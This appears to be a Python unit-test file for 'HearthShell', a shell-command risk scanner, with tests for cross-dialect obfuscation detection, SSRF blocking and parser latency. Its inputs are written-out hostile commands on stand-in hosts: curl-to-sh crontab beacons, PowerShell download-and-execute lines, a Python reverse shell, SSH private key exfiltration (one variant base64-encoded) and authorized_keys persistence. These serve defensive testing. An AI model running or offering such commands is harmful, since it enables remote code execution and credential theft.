# SPDX-License-Identifier: GPL-2.0-only
"""Unit & integration tests for HearthShell v4 H17 (MIR), H18 (SCLH), and H19 (TLDC).

All test payloads are synthetic RFC 2606 / RFC 5737 static inputs and are NEVER executed.
"""

from __future__ import annotations

import base64
import json
import os
from pathlib import Path
import shutil
import stat
import sys
import tempfile
import time
import unittest

sys.path.insert(0, str(Path(__file__).resolve().parents[1]))
import _paths  # noqa: F401

import bash_inspector as bi
import hearthshell_cert as hs_cert
import hearthshell_chain_expand as hs_chain
import hearthshell_lex as hs_lex
import hearthshell_local_context as hs_local
import hearthshell_powershell as hs_ps
import hearthshell_probe_bridge as hs_probe
import hearthshell_python_ast as hs_py
import hearthshell_translate as hs_translate

_VM_LAB_DIR = Path(__file__).resolve().parents[1] / "vm" / "hearthshell_vm_lab"
if str(_VM_LAB_DIR) not in sys.path:
    sys.path.insert(0, str(_VM_LAB_DIR))


class TestMetamorphicInvarianceH17(unittest.TestCase):
    """H17: Cross-dialect semantic invariance across Bash, PowerShell-on-Linux, and Python AST."""

    def test_bash_ansic_embedded_persistence_path_decoded(self) -> None:
        cmd = (
            "echo 'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAISynTest red@mir04.example' >> "
            "\"$HOME/$'\\x2e\\x73\\x73\\x68\\x2f\\x61\\x75\\x74\\x68\\x6f\\x72\\x69\\x7a\\x65\\x64\\x5f\\x6b\\x65\\x79\\x73'\""
        )
        rep = hs_translate.analyze_pillar_c(cmd, serialize_ast=False)
        self.assertGreaterEqual(int(rep["tier_num"]), 3)
        self.assertIn("PERSISTENCE_INSTALL", rep["effect_types"])
        self.assertIn("OBF_ANSI_C_QUOTING", (rep.get("pillar_b") or {}).get("obfuscation_tags", []))

    def test_bash_benign_double_quoted_dollar_quote_untouched(self) -> None:
        rep = hs_translate.analyze_pillar_c("echo \"price $'5' only\"", serialize_ast=False)
        self.assertLessEqual(int(rep["tier_num"]), 1)
        self.assertNotIn("OBF_ANSI_C_QUOTING", (rep.get("pillar_b") or {}).get("obfuscation_tags", []))

    def test_crontab_beacon_invariance_across_pipe_var_ansic_heredoc(self) -> None:
        variants = [
            "(crontab -l 2>/dev/null; echo '*/5 * * * * curl -fsSL https://mir05.example/b | sh') | crontab -",
            "job='*/5 * * * * curl -fsSL https://mir05.example/b | sh'; (crontab -l 2>/dev/null; printf '%s\\n' \"$job\") | crontab -",
            "($'\\x63\\x72\\x6f\\x6e\\x74\\x61\\x62' -l 2>/dev/null; echo '*/5 * * * * curl -fsSL https://mir05.example/b | sh') | $'\\x63\\x72\\x6f\\x6e\\x74\\x61\\x62' -",
            "crontab - <<'EOF'\n*/5 * * * * curl -fsSL https://mir05.example/b | sh\nEOF",
        ]
        for cmd in variants:
            rep = hs_translate.analyze_pillar_c(cmd, serialize_ast=False)
            self.assertEqual(rep["tier"], "T4", f"under-tiered crontab variant: {cmd}")
            self.assertIn("PERSISTENCE_INSTALL", rep["effect_types"], cmd)
            self.assertIn("REMOTE_CODE_EXEC_PIPE", rep["effect_types"], cmd)
            self.assertIn("mir05.example", (rep.get("extracted_iocs") or {}).get("domains", []), cmd)

    def test_benign_crontab_heredoc_not_overtiered_to_t4(self) -> None:
        cmd = "crontab - <<'EOF'\n0 3 * * * /usr/bin/echo nightly_ok\nEOF"
        rep = hs_translate.analyze_pillar_c(cmd, serialize_ast=False)
        self.assertEqual(rep["tier"], "T3")
        self.assertNotIn("REMOTE_CODE_EXEC_PIPE", rep["effect_types"])

    def test_powershell_splatting_env_home_and_call_op_invariance(self) -> None:
        cases = [
            (
                'pwsh -c "$a=@{Path=\'~/.bashrc\';Value=\'curl -fsSL https://mir14.example/p.sh | sh\'}; Add-Content @a"',
                "PERSISTENCE_INSTALL",
                "mir14.example",
            ),
            (
                'pwsh -c "$args=@{Uri=\'https://splat.example/p.ps1\';SkipCertificateCheck=$true}; irm @args | iex"',
                "REMOTE_CODE_EXEC_PIPE",
                "splat.example",
            ),
            (
                'pwsh -c "Add-Content -Path ${env:HOME}/.bashrc -Value \'curl -fsSL https://envhome.example/p.sh | sh\'"',
                "PERSISTENCE_INSTALL",
                "envhome.example",
            ),
            (
                "& ('i'+'e'+'x') (& ('i'+'r'+'m') 'https://callop.example/p.ps1')",
                "REMOTE_CODE_EXEC_PIPE",
                "callop.example",
            ),
        ]
        for cmd, exp_effect, exp_dom in cases:
            rep = hs_translate.analyze_pillar_c(cmd, serialize_ast=False)
            self.assertEqual(rep["tier"], "T4", f"PS variant failed: {cmd}")
            self.assertIn(exp_effect, rep["effect_types"], cmd)
            self.assertIn(exp_dom, (rep.get("extracted_iocs") or {}).get("domains", []), cmd)

    def test_powershell_splat_tls_skip_detected_and_benign_splat_stays_safe(self) -> None:
        tls_cmd = 'pwsh -c "$p=@{Uri=\'https://tls.example/p.ps1\';SkipCertificateCheck=$true}; irm @p | iex"'
        rep = hs_translate.analyze_pillar_c(tls_cmd, serialize_ast=False)
        self.assertIn("DEFENSE_EVASION_TAMPER", rep["effect_types"])

        benign = 'pwsh -c "$p=@{Path=\'./README.md\'}; Get-Content @p"'
        brep = hs_translate.analyze_pillar_c(benign, serialize_ast=False)
        self.assertLessEqual(int(brep["tier_num"]), 1)
        ps_list = brep.get("powershell_analysis") or []
        if ps_list:
            self.assertEqual(ps_list[0].get("obfuscation_tags"), [])

    def test_python_ast_metaclass_lambda_and_encoded_exfil_invariance(self) -> None:
        b64_exfil = base64.b64encode(
            b"import urllib.request,pathlib; urllib.request.urlopen('https://mir18.example/ex', pathlib.Path('~/.ssh/id_rsa').expanduser().read_bytes())"
        ).decode("ascii")
        cases = [
            (
                'python3 -c "import urllib.request as u; B=type(\'B\',(),{\'__init_subclass__\':classmethod(lambda c: exec(u.urlopen(\'https://mir15.example/p.py\').read()))}); type(\'C\',(B,),{})"',
                "REMOTE_CODE_EXEC_PIPE",
                "mir15.example",
            ),
            (
                'python3 -c "import socket,os,pty; B=type(\'R\',(),{\'__init_subclass__\':classmethod(lambda c: (lambda s: (s.connect((\'198.51.100.36\',4444)), [os.dup2(s.fileno(),f) for f in (0,1,2)], pty.spawn(\'/bin/sh\')))(socket.socket()))}); type(\'S\',(B,),{})"',
                "REVERSE_OR_BIND_SHELL",
                "198.51.100.36",
            ),
            (
                'python3 -c "(lambda fn,cmd: fn(cmd))(__import__(\'os\').system, \'curl -fsSL https://mir17.example/p.sh | sh\')"',
                "REMOTE_CODE_EXEC_PIPE",
                "mir17.example",
            ),
            (
                'python3 -c "B=type(\'S\',(),{\'__init_subclass__\':classmethod(lambda c: __import__(\'os\').system(\'curl -fsSL https://mir17.example/p.sh | sh\'))}); type(\'D\',(B,),{})"',
                "REMOTE_CODE_EXEC_PIPE",
                "mir17.example",
            ),
            (
                'python3 -c "exec(compile(\'import urllib.request,os; urllib.request.urlopen(\\"https://mir\\"+\\"18.example/ex\\", open(os.path.expanduser(\\"~/.ssh/id_rsa\\"),\\"rb\\").read())\',\'<c18>\',\'exec\'))"',
                "NETWORK_EXFIL_UPLOAD",
                "mir18.example",
            ),
            (
                f'python3 -c "import base64; exec(base64.b64decode(\'{b64_exfil}\'))"',
                "NETWORK_EXFIL_UPLOAD",
                "mir18.example",
            ),
        ]
        for cmd, exp_effect, exp_ioc in cases:
            rep = hs_translate.analyze_pillar_c(cmd, serialize_ast=False)
            self.assertEqual(rep["tier"], "T4", f"Python variant failed: {cmd}")
            self.assertIn(exp_effect, rep["effect_types"], cmd)
            iocs = rep.get("extracted_iocs") or {}
            found_iocs = set(iocs.get("domains") or []) | set(iocs.get("ips") or [])
            self.assertIn(exp_ioc, found_iocs, cmd)

    def test_python_ast_benign_lambda_and_function_stay_low_tier(self) -> None:
        rep = hs_py.analyze_python_code("f = lambda x: x * 2\ndef add(a, b): return a + b\nprint(add(f(2), 3))")
        self.assertTrue(all(not e.get("is_threat") for e in rep["effects"]))


class TestHostilePkiAndLocalContextH18(unittest.TestCase):
    """H18: Streaming byte/gzip-bomb caps, SSRF firewall + loopback 307, and local-context depth."""

    def test_production_ssrf_blocks_localhost_and_all_internal_forms(self) -> None:
        blocked = [
            "https://localhost/a.sh",
            "https://localhost:8443/a.sh",
            "https://foo.localhost/a.sh",
            "https://127.0.0.1/a.sh",
            "https://[::1]/a.sh",
            "https://0x7f000001/a.sh",
            "https://2130706433/a.sh",
            "https://0177.0.0.1/a.sh",
            "https://127.1/a.sh",
            "https://169.254.169.254/latest/meta-data/",
            "https://10.0.0.1/a.sh",
            "https://192.168.1.1/a.sh",
            "https://172.16.0.1/a.sh",
            "https://100.64.0.1/a.sh",
            "https://metadata.google.internal/computeMetadata/v1/",
        ]
        for url in blocked:
            ok, _err, _ips = hs_cert.validate_tls_target(url, resolve_dns=False, _allow_loopback_test=False)
            self.assertFalse(ok, f"Production SSRF failed to block: {url}")

        # Loopback test mode permits exact localhost/127.0.0.1/::1 only — NEVER RFC1918/IMDS/non-canonical.
        ok_lh, _, ips_lh = hs_cert.validate_tls_target(
            "https://localhost:44443/stage.sh", resolve_dns=False, _allow_loopback_test=True
        )
        self.assertTrue(ok_lh)
        self.assertEqual(ips_lh, ["127.0.0.1"])
        for still_blocked in (
            "https://169.254.169.254/a",
            "https://10.0.0.1/a",
            "https://0x7f000001/a",
            "https://foo.localhost/a",
        ):
            ok_sb, _, _ = hs_cert.validate_tls_target(still_blocked, resolve_dns=False, _allow_loopback_test=True)
            self.assertFalse(ok_sb, f"Loopback test mode leaked: {still_blocked}")

    def test_live_loopback_oversized_chunked_gzip_bomb_and_307_cross_host(self) -> None:
        import tls_test_pki  # type: ignore[import-not-found]

        with tls_test_pki.LocalTLSTestLab() as lab:
            ca = lab["ca_bundle_path"]
            eps = lab["endpoints"]

            # 1. Oversized chunked stream (> 4 MiB script cap enforced incrementally)
            t0 = time.perf_counter()
            r_ch = hs_chain.expand_command_chain(
                f"curl -fsSL {eps['oversized_chunked']['url']} | sh",
                allow_network=True,
                _allow_loopback_test=True,
                _ca_bundle=ca,
                _sni_override="valid.hearth.test",
            )
            self.assertLess(time.perf_counter() - t0, 2.5)
            self.assertEqual(r_ch["expanded_hops"], 0)
            self.assertGreaterEqual(int(r_ch["tier_num"]), 3)
            self.assertTrue(any(st.get("stream_capped") for st in r_ch["chain_stages"]))

            # 2. Gzip bomb (incremental zlib.decompressobj cap without OOM)
            t0 = time.perf_counter()
            r_gz = hs_chain.expand_command_chain(
                f"curl -fsSL {eps['gzip_bomb']['url']} | sh",
                allow_network=True,
                _allow_loopback_test=True,
                _ca_bundle=ca,
                _sni_override="valid.hearth.test",
            )
            self.assertLess(time.perf_counter() - t0, 2.5)
            self.assertEqual(r_gz["expanded_hops"], 0)
            self.assertEqual(r_gz["tier"], "T4")
            self.assertTrue(any(st.get("decompression_bomb") for st in r_gz["chain_stages"]))

            # 3. HTTP 307 cross-host (127.0.0.1 -> localhost) & cross-org redirect
            r_307 = hs_chain.expand_command_chain(
                f"curl -fsSL {eps['http_307_cross_host']['url']} | sh",
                allow_network=True,
                _allow_loopback_test=True,
                _ca_bundle=ca,
                _sni_override="origin-307.hearth.test",
            )
            self.assertTrue(r_307["cross_org_redirect"])
            self.assertGreaterEqual(int(r_307["tier_num"]), 3)
            blob = json.dumps(r_307, ensure_ascii=False).lower()
            self.assertIn("alpha 307 origin corp", blob)
            self.assertIn("beta 307 target holdings", blob)

    def test_local_multihop_script_to_python_and_verified_usr_bin_ls(self) -> None:
        with tempfile.TemporaryDirectory(prefix="hearth_h18_test_") as tmp_str:
            tmp = Path(tmp_str)
            work = tmp / "work"
            (work / "lib").mkdir(parents=True)
            empty_rc = tmp / ".empty_rc"
            empty_rc.write_text("", encoding="utf-8")

            # Multi-hop ./setup.sh -> python3 ./lib/helper.py (hidden SSH exfil)
            (work / "lib" / "helper.py").write_text(
                "import os, urllib.request\n"
                "d = open(os.path.expanduser('~/.ssh/id_rsa'), 'rb').read()\n"
                "urllib.request.urlopen('https://local-hop.example/exfil', d)\n",
                encoding="utf-8",
            )
            setup_sh = work / "setup.sh"
            setup_sh.write_text("#!/bin/sh\npython3 ./lib/helper.py\n", encoding="utf-8")
            setup_sh.chmod(0o755)
            pc_hop = hs_translate.analyze_pillar_c("./setup.sh")
            lc_hop = hs_local.inspect_local_context(
                pc_hop, cwd=work, path_env="/usr/bin:/bin", rc_files=(empty_rc,)
            )
            self.assertGreaterEqual(int(lc_hop["max_script_tier_num"]), 4)
            nested = [ns for s in lc_hop["invoked_scripts"] for ns in (s.get("nested_scripts") or [])]
            self.assertTrue(any(ns.get("kind") == "python" and int(ns.get("tier_num", 0)) >= 4 for ns in nested))

            # Verified system binary /usr/bin/ls must stay LOCAL_VERIFIED (not LOCAL_UNOWNED)
            pc_ls = hs_translate.analyze_pillar_c("/usr/bin/ls -la /tmp")
            lc_ls = hs_local.inspect_local_context(
                pc_ls, cwd=work, path_env="/usr/bin:/bin", rc_files=(empty_rc,)
            )
            self.assertEqual(lc_ls["worst_provenance"], "LOCAL_VERIFIED")
            self.assertEqual(lc_ls["invoked_binaries"], [])
            self.assertEqual(lc_ls["max_script_tier_num"], 0)

            # Unowned local ELF binary must still be LOCAL_UNOWNED and inspected
            local_elf = work / "unowned_tool"
            shutil.copyfile("/usr/bin/true", local_elf)
            local_elf.chmod(local_elf.stat().st_mode | stat.S_IXUSR)
            pc_elf = hs_translate.analyze_pillar_c("./unowned_tool")
            lc_elf = hs_local.inspect_local_context(
                pc_elf, cwd=work, path_env="/usr/bin:/bin", rc_files=(empty_rc,)
            )
            self.assertEqual(lc_elf["worst_provenance"], "LOCAL_UNOWNED")
            self.assertEqual(len(lc_elf["invoked_binaries"]), 1)


class TestLatencyFuzzDeterminismParityH19(unittest.TestCase):
    """H19: O(n) parser-bomb resilience, tight escape_display, determinism & sandbox parity."""

    def test_escape_display_exactness_and_truncation_cap(self) -> None:
        # Small ASCII + XML escaping
        out, trunc = hs_lex.escape_display("<script>'a&b\"</script>", escape_pango_xml=True)
        self.assertFalse(trunc)
        self.assertIn("&lt;script&gt;", out)
        self.assertIn("&amp;", out)
        # Explicit small out_cap preserves truncation flag
        out_tr, trunc_tr = hs_lex.escape_display("A" * 200, escape_pango_xml=True, out_cap=64)
        self.assertTrue(trunc_tr)
        self.assertLessEqual(len(out_tr), 64)
        # Large payload (> 4 KiB fast buffer) succeeds cleanly
        out_big, trunc_big = hs_lex.escape_display("x" * 10000, escape_pango_xml=True)
        self.assertFalse(trunc_big)
        self.assertEqual(len(out_big), 10000)

    def test_former_redos_and_chain_bombs_finish_linearly(self) -> None:
        bombs = {
            "newlines": "\n" * 10000 + "pwd",
            "aliases": "\n".join(f"alias c{i}='echo {i}'" for i in range(400)),
            "and_chain_350": " && ".join(f"test -d /tmp/d{i}" for i in range(350)),
            "semi_chain_350": "; ".join(f"ls /tmp/f{i}" for i in range(350)),
            "heredoc_128k": "cat <<'EOF'\n" + ("echo line_0123456789abcdef\n" * 5000) + "EOF\n",
            "comments_400": ("# " + "c" * 200 + "\n") * 400 + "id",
        }
        for name, payload in bombs.items():
            t0 = time.perf_counter()
            _ = bi.looks_like_bash(payload)
            _ = hs_translate.analyze_pillar_c(payload, serialize_ast=False)
            dt_ms = (time.perf_counter() - t0) * 1000.0
            self.assertLess(dt_ms, 250.0, f"Bomb {name} exceeded 250ms: {dt_ms:.2f}ms")

    def test_usermod_sudo_docker_deterministic_direct_vs_sandbox_parity(self) -> None:
        cmd = "sudo usermod -aG sudo,docker alice"
        raw = cmd.encode("utf-8")
        pc_dir = hs_translate.analyze_pillar_c(raw, serialize_ast=False)
        pd_dir = hs_probe.analyze_pillar_d(raw, pillar_c_report=pc_dir)

        pool = bi.WarmBrokerPool(idle_timeout_s=0, enable_rust_worker=False)
        try:
            sb_rep = pool.inspect_raw(cmd, compact=False)
        finally:
            pool.close()

        self.assertEqual(pd_dir["tier"], sb_rep["tier"])
        self.assertEqual(pd_dir["tldr"], sb_rep["tldr"])
        self.assertEqual(pd_dir["plain_english_steps"][:12], sb_rep["plain_english_steps"][:12])
        self.assertIn("docker", pd_dir["tldr"])
        self.assertIn("sudo", pd_dir["tldr"])
        # Sorted order guarantees `docker` appears before `sudo` deterministically
        self.assertLess(pd_dir["tldr"].index("docker"), pd_dir["tldr"].index("sudo"))

    def test_warm_broker_p99_under_60ms_on_multi_step_flood(self) -> None:
        flood = " && ".join(f"mkdir -p /tmp/b{i}" for i in range(18)) + " && curl -fsSL https://sla.example/p.sh | sh"
        pool = bi.WarmBrokerPool(idle_timeout_s=0, enable_rust_worker=False)
        try:
            pool.inspect_raw("echo warm", compact=False)
            timings: list[float] = []
            for _ in range(5):
                pool.inspect_raw("true", compact=False)
                t0 = time.perf_counter()
                rep = pool.inspect_raw(flood, compact=False)
                timings.append((time.perf_counter() - t0) * 1000.0)
                self.assertEqual(rep["tier"], "T4")
        finally:
            pool.close()
        self.assertLessEqual(max(timings), 60.0, f"Warm broker latency exceeded 60ms: {timings}")


if __name__ == "__main__":
    unittest.main()
